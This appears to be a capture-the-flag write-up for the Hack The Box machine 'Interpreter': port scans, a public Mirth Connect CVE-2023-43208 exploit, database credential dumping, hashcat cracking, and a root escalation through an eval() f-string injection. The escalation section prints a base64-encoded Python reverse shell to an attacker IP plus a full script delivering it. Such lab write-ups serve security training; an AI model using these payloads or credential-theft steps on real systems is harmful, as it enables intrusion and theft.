---
title: "HTB Interpreter: Linux Machine Writeup"
date: 2026-02-22 00:00:00 +0530
categories: [Walkthroughs]
target_type: Machine
os: Linux
difficulty: Medium
tags: [htb, linux, walkthrough, privilege-escalation, cve-2023-43208, cve-2023-37679, mirth-connect, java-deserialization, flask, ssti, eval, java-keystore, hashcat, pbkdf2, mysql, ssh, nmap, rustscan]
description: "HTB Interpreter Linux machine writeup: enumeration, Mirth Connect CVE-2023-43208 pre-auth RCE via Java deserialization, MariaDB credential access, Java keystore password decryption, PBKDF2-HMAC-SHA256 hash cracking, and Flask eval SSTI privilege escalation to root."
image:
  path: /assets/img/posts/htb-interpreter/cover.png
  alt: HTB Interpreter cover image
---

> Machine: [Interpreter](https://app.hackthebox.com/machines/Interpreter) (HTB Linux)
> Notion: [Interpreter](https://app.notion.com/p/30fce541ac89803fb22bd45d700f2615)

## Difficulty: Medium

## Enumeration

### Rustscan

```text
rustscan -a 10.129.2.35 -- -sVC -T4 -A
```

```text
Open 10.129.2.35:22
Open 10.129.2.35:80
Open 10.129.2.35:443
Open 10.129.2.35:6661
```

### Nmap

```text
PORT     STATE SERVICE  REASON         VERSION
22/tcp   open  ssh      syn-ack ttl 63 OpenSSH 9.2p1 Debian 2+deb12u7 (protocol 2.0)
| ssh-hostkey:
|   256 07:eb:d1:b1:61:9a:6f:38:08:e0:1e:3e:5b:61:03:b9 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBDVuD7K78VPFJrRRqOF1sCo4+cr9vm+x+VG1KLHzsgeEp3WWH2MIzd0yi/6eSzNDprifXbxlBCdvIR/et0G0lKI=
|   256 fc:d5:7a:ca:8c:4f:c1:bd:c7:2f:3a:ef:e1:5e:99:0f (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILAfcF/jsYtk8PnokOcYPpkfMdPrKcKdjel2yqgNEtU3
80/tcp   open  http     syn-ack ttl 63 Jetty
|_http-title: Mirth Connect Administrator
|_http-favicon: Unknown favicon MD5: 62BE2608829EE4917ACB671EF40D5688
| http-methods:
|   Supported Methods: GET HEAD TRACE OPTIONS
|_  Potentially risky methods: TRACE
443/tcp  open  ssl/http syn-ack ttl 63 Jetty
| http-methods:
|_  Supported Methods: GET HEAD OPTIONS
|_http-title: Mirth Connect Administrator
| ssl-cert: Subject: commonName=mirth-connect
| Issuer: commonName=Mirth Connect Certificate Authority
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-09-19T12:50:05
| Not valid after:  2075-09-19T12:50:05
| MD5:   c251:9050:6882:4177:9dbc:c609:d325:dd54
| SHA-1: 3f2b:a7d8:5c81:9ecf:6e15:cb6a:fdc6:df02:8d9b:1179
6661/tcp open  unknown  syn-ack ttl 63
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router|storage-misc|phone
Running (JUST GUESSING): Linux 5.X|4.X|2.6.X (95%), MikroTik RouterOS 7.X (94%), HP embedded (93%), Google Android 10.X (92%)
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:2.6.32 cpe:/o:linux:linux_kernel:6.0 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3 cpe:/o:h:p:p2000_g3 cpe:/o:google:android:10
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Linux 5.0 - 5.14 (95%), OpenWrt 21.02 (Linux 5.4) (95%), OpenWrt 22.03 (Linux 5.10) (95%), Linux 4.15 - 5.19 (95%), Linux 2.6.32 (95%), Linux 5.0 (94%), Linux 6.0 (94%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (94%), HP P2000 G3 NAS device (93%), Linux 4.19 (93%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.95%E=4%D=2/22%OT=22%CT=%CU=34266%PV=Y%DS=2%DC=T%G=N%TM=699B2DC2%P=x86_64-pc-linux-gnu)
SEQ(SP=104%GCD=1%ISR=10C%TI=Z%CI=Z%II=I%TS=A)
SEQ(SP=FE%GCD=1%ISR=10B%TI=Z%CI=Z%II=I%TS=A)
OPS(O1=M442ST11NW7%O2=M442ST11NW7%O3=M442NNT11NW7%O4=M442ST11NW7%O5=M442ST11NW7%O6=M442ST11)
WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)
ECN(R=Y%DF=Y%T=40%W=FAF0%O=M442NNSNW7%CC=Y%Q=)
T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)
T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)
IE(R=Y%DFI=N%T=40%CD=S)

Uptime guess: 32.720 days (since Wed Jan 21 04:38:06 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=260 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 22/tcp)
HOP RTT       ADDRESS
1   253.42 ms 10.10.14.1
2   250.06 ms 10.129.2.35
```

### Web Services

#### Port 80 / 443 - Mirth Connect Administrator

The web interface on ports 80 (HTTP) and 443 (HTTPS) runs a **Mirth Connect** instance (Jetty server). Mirth Connect is a healthcare integration engine (NextGen Connect) used for HL7 message processing.

![Interpreter screenshot 1](/assets/img/posts/htb-interpreter/interpreter-01.png)

![Interpreter screenshot 2](/assets/img/posts/htb-interpreter/interpreter-02.png)

### CVE-2023-43208: Pre-Auth RCE via Java Deserialization

The Mirth Connect version **4.4.0** is vulnerable to **CVE-2023-43208**: a pre-authentication Remote Code Execution via Java deserialization in the `/api/users` endpoint.

**Vulnerability Details:**
- The `/api/users` endpoint accepts XML data
- Uses Apache Commons Collections4 library with vulnerable `ChainedTransformer` gadget chain
- The `EventBindingInvocationHandler` triggers deserialization during `compareTo` method call
- Allows arbitrary command execution as the `mirth` user

Reference: [CVE-2023-43208 Writeup by Horizon3.ai](https://horizon3.ai/attack-research/disclosures/writeup-for-cve-2023-43208-nextgen-mirth-connect-pre-auth-rce/)

![Interpreter screenshot 3](/assets/img/posts/htb-interpreter/interpreter-03.png)

### Exploitation

Using the public exploit for CVE-2023-43208:

```bash
python3 p.py -u https://interpreter.htb -lh 10.10.14.247 -lp 4444
```

The exploit:
1. Detects Mirth Connect instance and version via `/api/server/version`
2. Confirms version 4.4.0 is vulnerable (patched in 4.4.1)
3. Builds a malicious XML payload using Commons Collections `ChainedTransformer` gadget chain
4. Sends the payload to `/api/users` endpoint with `X-Requested-With: OpenAPI` header
5. The gadget chain: `ConstantTransformer(Runtime.class)` → `InvokerTransformer(getMethod)` → `InvokerTransformer(invoke)` → `InvokerTransformer(exec)`
6. Achieves reverse shell as `mirth` user

```bash
penelope -p 4444
### Got reverse shell as mirth user
```


### Post-Exploitation: Mirth Connect Configuration

```bash
mirth@interpreter:/usr/local/mirthconnect/conf$ cat mirth.properties | grep -E 'user|password'
database.username = mirthdb
database.password = MirthPass123!
```

```bash
mirth@interpreter:/usr/local/mirthconnect/conf$ mysql -u mirthdb -p
```

```sql
MariaDB [mc_bdd_prod]> select * from PERSON_PASSWORD;
+-----------+----------------------------------------------------------+---------------------+
| PERSON_ID | PASSWORD                                                 | PASSWORD_DATE       |
+-----------+----------------------------------------------------------+---------------------+
|         2 | u/+LBBOUnadiyFBsMOoIDPLbUR0rk59kEkPU17itdrVWA/kLMt3w+w== | 2025-09-19 09:22:28 |
+-----------+----------------------------------------------------------+---------------------+

MariaDB [mc_bdd_prod]> select * from PERSON;
+----+----------+-----------+----------+--------------+----------+-------+-------------+-------------+---------------------+--------------------+--------------+------------------+-----------+------+---------------+----------------+-------------+
| ID | USERNAME | FIRSTNAME | LASTNAME | ORGANIZATION | INDUSTRY | EMAIL | PHONENUMBER | DESCRIPTION | LAST_LOGIN          | GRACE_PERIOD_START | STRIKE_COUNT | LAST_STRIKE_TIME | LOGGED_IN | ROLE | COUNTRY       | STATETERRITORY | USERCONSENT |
+----+----------+-----------+----------+--------------+----------+-------+-------------+-------------+---------------------+--------------------+--------------+------------------+-----------+------+---------------+----------------+-------------+
|  2 | sedric   |           |          |              | NULL     |       |             |             | 2025-09-21 17:56:02 | NULL               |            0 | NULL             |           | NULL | United States | NULL           |           0 |
+------+----------+-----------+----------+--------------+----------+-------+-------------+-------------+---------------------+--------------------+--------------+------------------+-----------+------+---------------+----------------+-------------+
```

### Java Keystore Password Recovery

The password hash is stored in the Java keystore:

```bash
mirth@interpreter:/usr/local/mirthconnect/conf$ grep -i 'keystore\|storepass' mirth.properties
keystore.path = ${dir.appdata}/keystore.jks
keystore.storepass = 5GbU5HGTOOgE
keystore.keypass = tAuJfQeXdnPw
keystore.type = JCEKS
```

The keystore contains the master key for decrypting the password blob:

```bash
ls -la /var/lib/mirthconnect/keystore.jks
-rwxr-xr-x 1 mirth mirth 3622 Feb 22 05:18 /var/lib/mirthconnect/keystore.jks
```

### Password Hash Cracking: PBKDF2-HMAC-SHA256

The password uses **PBKDF2-HMAC-SHA256** with:
- Algorithm: PBKDF2-HMAC-SHA256
- Iterations: 600,000
- Salt: 8 random bytes (Base64: `u/+LBBOUnac=`)
- Key Size: 256 bits
- Format: Base64 encoded hash

```bash
hashcat -a 0 -m 10900 \
  "sha256:600000:u/+LBBOUnac=:YshQbDDqCAzy21EdK5OfZBJD1Ne4rXa1VgP5CzLd8Ps=" \
  /usr/share/wordlists/rockyou.txt
```

```
sha256:600000:u/+LBBOUnac=:YshQbDDqCAzy21EdK5OfZBJD1Ne4rXa1VgP5CzLd8Ps=:snowflake1
```

Password cracked: **snowflake1**

### SSH as sedric

```bash
ssh sedric@interpreter.htb
### Password: snowflake1
```

## Privilege Escalation: Flask eval SSTI

### Enumeration as sedric

```bash
sedric@interpreter:/tmp$ cat /usr/local/bin/notif.py
```

The `/usr/local/bin/notif.py` is a Flask server running on localhost:54321 with an `/addPatient` endpoint. It accepts XML data, parses it, and uses `eval()` on a template string: a **Server-Side Template Injection (SSTI)** via `eval()`.

Key vulnerability in `template()` function:
```python
def template(first, last, sender, ts, dob, gender):
    pattern = re.compile(r"^[a-zA-Z0-9._'\"(){}=+/]+$")
    for s in [first, last, sender, ts, dob, gender]:
        if not pattern.fullmatch(s):
            return "[INVALID_INPUT]"
    # ...
    template = f"Patient {first} {last} ({gender}), {{datetime.now().year - year_of_birth}} years old, received from {sender} at {ts}"
    try:
        return eval(f"f'''{template}'''")  # VULNERABLE: eval on f-string
    except Exception as e:
        return f"[EVAL_ERROR] {e}"
```

The regex allows characters like `{` `}` `'` `"` `(` `)` `=` `+` `/`: enough to craft a payload.

### Exploitation: SSTI via eval()

The `eval(f"f'''{template}'''")` evaluates the template as an f-string, allowing code execution via `__import__` and `subprocess`.

Payload in `firstname` field:
```python
{exec(__import__('base64').b64decode('aW1wb3J0IHNvY2tldCxzdWJwcm9jZXNzLG9zO3M9c29ja2V0LnNvY2tldCgpO3MuY29ubmVjdCgoJzEwLjEwLjE0LjI0NycsNDQ0NCkpO29zLmR1cDIocy5maWxlbm8oKSwwKTtvcy5kdXAyKHMuZmlsZW5vKCksMSk7b3MuZHVwMihzLmZpbGVubygpLDIpO3N1YnByb2Nlc3MuY2FsbChbJy9iaW4vc2gnXSk=').decode())}
```

This decodes to a Python reverse shell payload.

```bash
python3 -c "
import requests
payload = '{exec(__import__(\"base64\").b64decode(\"aW1wb3J0IHNvY2tldCxzdWJwcm9jZXNzLG9zO3M9c29ja2V0LnNvY2tldCgpO3MuY29ubmVjdCgoJzEwLjEwLjE0LjI0NycsNDQ0NCkpO29zLmR1cDIocy5maWxlbm8oKSwwKTtvcy5kdXAyKHMuZmlsZW5vKCksMSk7b3MuZHVwMihzLmZpbGVubygpLDIpO3N1YnByb2Nlc3MuY2FsbChbJy9iaW4vc2gnXSk=\").decode())}'
xml = f'''<patient>
  <firstname>{payload}</firstname>
  <lastname>Doe</lastname>
  <sender_app>MirthConnect</sender_app>
  <timestamp>2025/01/01</timestamp>
  <birth_date>01/01/1990</birth_date>
  <gender>M</gender>
</patient>'''
import urllib.request
req = urllib.request.Request('http://127.0.0.1:54321/addPatient', data=xml.encode(), headers={'Content-Type':'application/xml'}, method='POST')
print(urllib.request.urlopen(req).read())
"
```

```bash
penelope -p 4444
### Got reverse shell as root
```


## Root Achieved

```bash
root@interpreter:/usr/local/bin# id
uid=0(root) gid=0(root) groups=0(root)
```

PWNED!

---

**Summary of Attack Chain:**
1. **Enumeration**: Nmap reveals Mirth Connect on ports 80/443
2. **Initial Foothold**: CVE-2023-43208 (Java deserialization) → RCE as `mirth` user
3. **Credential Access**: MariaDB credentials from config → cracked password hash (PBKDF2-HMAC-SHA256) → SSH as `sedric`
4. **Privilege Escalation**: Flask `eval()` SSTI in `/usr/local/bin/notif.py` → RCE as `root`